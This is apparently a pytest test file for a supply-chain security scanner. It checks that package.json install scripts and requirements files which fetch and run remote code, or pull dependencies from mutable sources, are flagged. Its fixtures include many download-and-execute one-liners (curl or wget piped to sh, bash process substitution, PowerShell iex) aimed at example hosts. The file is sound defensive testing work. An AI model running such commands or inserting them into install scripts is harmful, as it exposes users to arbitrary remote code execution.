"""Where dependencies come from (#173): install scripts that download and run code,
dependencies from addresses that can change, any version, and extra package indexes."""

import json
from pathlib import Path

import pytest

from zero_token_guard.detectors import SourceFile, SourcesDetector
from zero_token_guard.detectors.packages.sources import downloads_and_runs

HASH = "0123456789abcdef0123456789abcdef01234567"


def found(text, name="package.json"):
    detector = SourcesDetector()
    assert detector.handles(Path(name))
    return [(f.rule_id, f.line) for f in detector.scan(SourceFile(Path(name), text))]


def scripts(**commands):
    return json.dumps({"name": "shop", "scripts": commands}, indent=2)


def dependency(spec, table="dependencies"):
    return json.dumps({"name": "shop", table: {"pkg": spec}}, indent=2)


# --- install scripts --------------------------------------------------------------------------


@pytest.mark.parametrize(
    "command",
    [
        "curl http://example.com/a.sh | sh",
        "curl -fsSL https://get.example.com | sudo bash",
        "wget -qO- https://get.example.com/x | bash",
        "curl -s https://x.example/a.js | node",
        "curl -fsSL https://x.example/i.sh -o i.sh && sh i.sh",
        "wget https://x.example/i -O ./setup && chmod +x ./setup && ./setup",
        "bash <(curl -s https://x.example/a.sh)",
        'eval "$(curl -s https://x.example/env)"',
        'powershell -c "iex (irm https://x.example/a.ps1)"',
        "powershell -c \"iex (New-Object Net.WebClient).DownloadString('https://x.example')\"",
    ],
)
@pytest.mark.parametrize("script", ["preinstall", "install", "postinstall", "prepare"])
def test_install_scripts_that_download_and_run_code(script, command):
    assert found(scripts(**{script: command})) == [("ZTG-PKG-007", 4)]


@pytest.mark.parametrize(
    "command",
    [
        "node scripts/build.js",
        "husky install",
        "node-gyp rebuild",
        "prebuild-install || node-gyp rebuild",
        "curl -fsSL https://x.example/a.tgz -o a.tgz && tar xzf a.tgz && node build.js",
        "curl -o data.json https://x.example/data.json",
        "patch-package",
    ],
)
def test_install_scripts_that_do_not_download_and_run_code(command):
    assert found(scripts(postinstall=command)) == []


def test_other_scripts_do_not_run_on_install():
    assert found(scripts(test="curl http://x.example/a.sh | sh", start="node .")) == []


def test_the_message_shows_only_the_host():
    text = scripts(postinstall="curl https://user:secret@x.example/a.sh?token=abc | sh")
    [finding] = SourcesDetector().scan(SourceFile(Path("package.json"), text))
    assert finding.message.endswith("postinstall runs code from x.example")
    assert "secret" not in finding.message and "abc" not in finding.message


# --- dependencies of package.json -------------------------------------------------------------


@pytest.mark.parametrize(
    ("spec", "rule"),
    [
        ("http://x.example/pkg-1.0.0.tgz", "ZTG-PKG-005"),
        ("git+http://x.example/pkg.git", "ZTG-PKG-005"),
        ("git://github.com/owner/pkg.git", "ZTG-PKG-005"),
        ("github:owner/pkg", "ZTG-PKG-008"),
        ("owner/pkg", "ZTG-PKG-008"),
        ("owner/pkg#main", "ZTG-PKG-008"),
        ("gitlab:owner/pkg#v1.0.0", "ZTG-PKG-008"),
        ("git+https://github.com/owner/pkg.git", "ZTG-PKG-008"),
        ("git+ssh://git@github.com/owner/pkg.git#semver:^1.0", "ZTG-PKG-008"),
        ("git@github.com:owner/pkg.git", "ZTG-PKG-008"),
        ("https://x.example/pkg-1.0.0.tgz", "ZTG-PKG-008"),
        ("*", "ZTG-PKG-009"),
        ("latest", "ZTG-PKG-009"),
        ("", "ZTG-PKG-009"),
    ],
)
@pytest.mark.parametrize("table", ["dependencies", "devDependencies", "optionalDependencies"])
def test_dependencies_from_addresses_that_can_change(table, spec, rule):
    assert found(dependency(spec, table)) == [(rule, 4)]


@pytest.mark.parametrize(
    "spec",
    [
        "^1.2.0",
        "1.x",
        ">=1 <2",
        "npm:lodash@^4.17.21",
        "workspace:*",
        "file:../pkg",
        "link:../pkg",
        f"github:owner/pkg#{HASH}",
        f"git+https://github.com/owner/pkg.git#{HASH}",
        f"owner/pkg#{HASH}",
    ],
)
def test_dependencies_with_a_fixed_source(spec):
    assert found(dependency(spec)) == []


def test_peer_dependencies_are_not_installed_from_their_address():
    assert found(dependency("*", "peerDependencies")) == []


def test_the_line_of_each_dependency():
    text = """{
  "name": "shop",
  "dependencies": {
    "express": "^4.19.0",
    "left-pad": "latest"
  },
  "devDependencies": {
    "left-pad": "*"
  }
}
"""
    assert found(text) == [("ZTG-PKG-009", 5), ("ZTG-PKG-009", 8)]


@pytest.mark.parametrize("text", ["", "{", "[]", '{"scripts": 3, "dependencies": [1]}'])
def test_broken_package_json(text):
    assert found(text) == []


# --- requirements files -----------------------------------------------------------------------


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("pkg @ http://x.example/pkg-1.0.tar.gz\n", [("ZTG-PKG-005", 1)]),
        ("flask\n-i http://pypi.company.example/simple\n", [("ZTG-PKG-005", 2)]),
        ("--find-links http://x.example/wheels\nflask\n", [("ZTG-PKG-005", 1)]),
        ("git+git://github.com/owner/pkg\n", [("ZTG-PKG-005", 1)]),
        ("pkg @ git+https://github.com/owner/pkg.git@main\n", [("ZTG-PKG-008", 1)]),
        ("-e git+https://github.com/owner/pkg.git#egg=pkg\n", [("ZTG-PKG-008", 1)]),
        ("git+ssh://git@github.com/owner/pkg.git\n", [("ZTG-PKG-008", 1)]),
        ("pkg@https://x.example/pkg-1.0.tar.gz\n", [("ZTG-PKG-008", 1)]),
        (
            "flask\n--extra-index-url https://pypi.company.example/simple\n",
            [("ZTG-PKG-010", 2)],
        ),
        (
            "--index-url https://pypi.company.example/simple\n"
            "--extra-index-url https://pypi.org/simple\nflask\n",
            [("ZTG-PKG-010", 2)],
        ),
    ],
)
def test_requirements(text, expected):
    assert found(text, "requirements.txt") == expected


@pytest.mark.parametrize(
    "text",
    [
        "flask==3.1.0\nrequests>=2  # see https://example.com\n",
        f"pkg @ git+https://github.com/owner/pkg.git@{HASH}\n",
        f"-e git+https://github.com/owner/pkg.git@{HASH}#egg=pkg\n",
        "pkg @ https://x.example/pkg-1.0.tar.gz#sha256=" + "ab" * 32 + "\n",
        "https://x.example/pkg-1.0.whl --hash=sha256:" + "ab" * 32 + "\n",
        "--index-url https://pypi.company.example/simple\nflask\n",
        "--extra-index-url https://pypi.org/simple\nflask\n",
        "--extra-index-url https://pypi.company.example/simple\n",  # nothing to install
        "-r base.txt\n-c constraints.txt\n-e .\n./local\nfile:///tmp/pkg\n",
    ],
)
def test_requirements_with_fixed_sources(text):
    assert found(text, "requirements.txt") == []


def test_requirements_show_only_the_host():
    text = "flask\n--extra-index-url https://user:secret@pypi.company.example/simple\n"
    [finding] = SourcesDetector().scan(SourceFile(Path("requirements-dev.txt"), text))
    assert "pypi.company.example" in finding.message and "secret" not in finding.message


def test_other_files_are_not_read():
    detector = SourcesDetector()
    for name in ("setup.py", "Pipfile", "app.js", "pyproject.toml"):
        assert not detector.handles(Path(name))


# Correccion - Poll: -c, -e and names that only start like an interpreter (#162)
@pytest.mark.parametrize(
    "command, runs",
    [
        ("curl https://x.example | bash -e", True),
        ("curl https://x.example | sudo -E sh -s -- --yes", True),
        ("curl https://x.example | node", True),
        ('/bin/bash -c "$(curl -fsSL https://x.example/install.sh)"', True),
        ("curl https://x.example | bash -c 'cat > out'", False),
        ("curl https://x.example | python3 -c 'import json, sys'", False),
        ("curl https://x.example | ruby -e 'puts STDIN.read.size'", False),
        ("curl https://x.example | perl -wlne 'print'", False),
        ("curl https://x.example | zsh-pip-clean-packages", False),
    ],
)
def test_downloads_and_runs(command, runs):
    assert downloads_and_runs(command) is runs
